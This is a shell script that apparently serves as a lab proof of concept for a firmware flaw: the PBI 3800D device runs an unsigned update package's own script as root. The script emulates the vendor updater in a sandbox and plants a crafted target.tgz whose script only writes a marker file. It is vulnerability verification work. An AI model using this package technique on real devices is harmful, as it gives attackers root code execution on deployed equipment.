#!/usr/bin/env bash
# Level-2 (qemu-user) check of the PBI 3800D update entry script "forceupgrade".
#
# The main application CB7102.bin (started as root by config/rcS) runs "forceupgrade &" when a
# package has been placed in the FTP/web upload directory /var/ftp/pub (strings: "forceupgrade &",
# "master_upgrade &", "/var/ftp/pub/target.tgz"). The vendor script below is byte-identical to
# target.tgz!target/main/forceupgrade. It is run under qemu-sh4 (Debian sh4 BusyBox as /bin/sh,
# standing in for the device BusyBox) inside a bubblewrap jail that only exposes the lab tree,
# with uid 0 *inside the user namespace* (the device runs the script as root).
#
# The "update package" is attacker-controlled and unsigned: a target.tgz whose target/main/forceupgrade
# is an arbitrary script. No vendor check runs before the package's own script is executed.
#
# Usage: l2_unsigned_update.sh <evidence_runtime_dir> <vendor_target_tree> <work_dir>
set -euo pipefail
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH
RT=$1; VENDOR=$2; W=$3
J=$W/jail
rm -rf "$J" "$W/jaildeps" "$W/pkg"
mkdir -p "$J"/{bin,sbin,dev,proc,tmp,var/ftp/pub,root,usr/bin,etc}

dpkg-deb -x "$RT/busybox-static_1.38.0-3_sh4.deb" "$W/jaildeps"
# only guest ELF of the jail: /emu/real/bin/busybox (SH4). Every executable name used by the scripts
# is a symlink to the x86-64 trampoline /emu/xh, which enters qemu-sh4 on that busybox (no binfmt_misc
# on the host; qemu-sh4 10.2.1 does not re-enter itself on guest execve).
mkdir -p "$J/emu/real/bin"
cp "$W/jaildeps/usr/bin/busybox" "$J/emu/real/bin/busybox"; chmod 755 "$J/emu/real/bin/busybox"
cp /usr/bin/qemu-sh4 "$J/emu/qemu-sh4"                 # static x86-64 emulator
( cd "$(dirname "$0")" && CGO_ENABLED=0 GOCACHE="$W/.gocache" GOPATH="$W/.gopath" GOTOOLCHAIN=local \
    "$HOME/.local/go/bin/go" build -trimpath -ldflags "-s -w" -o "$J/emu/xh" xh.go )
for a in sh tar chmod mv rm touch cat ls id sleep uname date sha256sum head readlink mkdir tr cmp; do ln -s /emu/xh "$J/bin/$a"; done

# --- device side: the genuine vendor script and version file ---
cp "$VENDOR/main/forceupgrade" "$J/bin/forceupgrade"; chmod 755 "$J/bin/forceupgrade"
cp "$VENDOR/main/version" "$J/root/version"

# --- attacker side: crafted, unsigned update package dropped into /var/ftp/pub ---
mkdir -p "$W/pkg/target/main"
cat > "$W/pkg/target/main/forceupgrade" <<'EOF'
#!/bin/sh
# attacker-controlled "updater" shipped inside the unsigned update package (lab marker only)
echo "[pkg-script] package-supplied script is running: $(id) | argv0=$0"
echo "B04-18-UNSIGNED-UPDATE-POC" > /tmp/pwned_by_unsigned_package
echo "[pkg-script] wrote /tmp/pwned_by_unsigned_package: $(cat /tmp/pwned_by_unsigned_package)"
EOF
echo 'MAIN_VERSION:38PR0099 PBIAPP:99 FPGA:0217 KERNEL:02 MODULES:02' > "$W/pkg/target/main/version"
echo 'attacker replacement for the main application (placeholder)' > "$W/pkg/target/main/CB7102.bin"
# Uncompressed tar named target.tgz: the stand-in Debian BusyBox tar lacks the transparent gzip
# detection that the device tar has (the vendor script calls "tar -xvf <file>.tgz" without -z).
tar -C "$W/pkg" -cf "$J/var/ftp/pub/target.tgz" --owner=0 --group=0 --mtime='2026-12-29 00:00:00' target


cat > "$J/tmp/run.sh" <<'EOF'
echo "== lab jail: $(id) | $(uname -m) under qemu-sh4 user mode | /bin/sh -> $(readlink /bin/sh) | /bin/tar -> $(readlink /bin/tar) =="
echo "== /bin/forceupgrade is the vendor script (first line): $(head -1 /bin/forceupgrade) =="
echo "== /bin/forceupgrade before the test (vendor script from target.tgz) =="
sha256sum /bin/forceupgrade
ls -la /var/ftp/pub /bin/forceupgrade
echo "== package dropped into /var/ftp/pub (as the web upload / FTP would do) =="
ls -la /var/ftp/pub/target.tgz
tar -tvf /var/ftp/pub/target.tgz
echo "== run the vendor script exactly as 'forceupgrade &' does (output starts) =="
sh /bin/forceupgrade
echo "== vendor script exit code: $? =="
echo "== /bin/forceupgrade after the test =="
ls -la /bin/forceupgrade
head -3 /bin/forceupgrade
echo "== files created by the package-supplied script =="
ls -la /tmp/pwned_by_unsigned_package
cat /tmp/pwned_by_unsigned_package
echo "== upgrade directory after the test =="
ls -la /var/ftp/pub
EOF
chmod 755 "$J/tmp/run.sh"

bwrap --unshare-all --die-with-parent --uid 0 --gid 0 \
    --ro-bind "$J" / --dev /dev --ro-bind /proc /proc \
    --bind "$J/bin" /bin --bind "$J/tmp" /tmp --bind "$J/var/ftp/pub" /var/ftp/pub \
    --chdir / -- /emu/qemu-sh4 /emu/real/bin/busybox sh /tmp/run.sh
echo "bwrap exit code: $?"
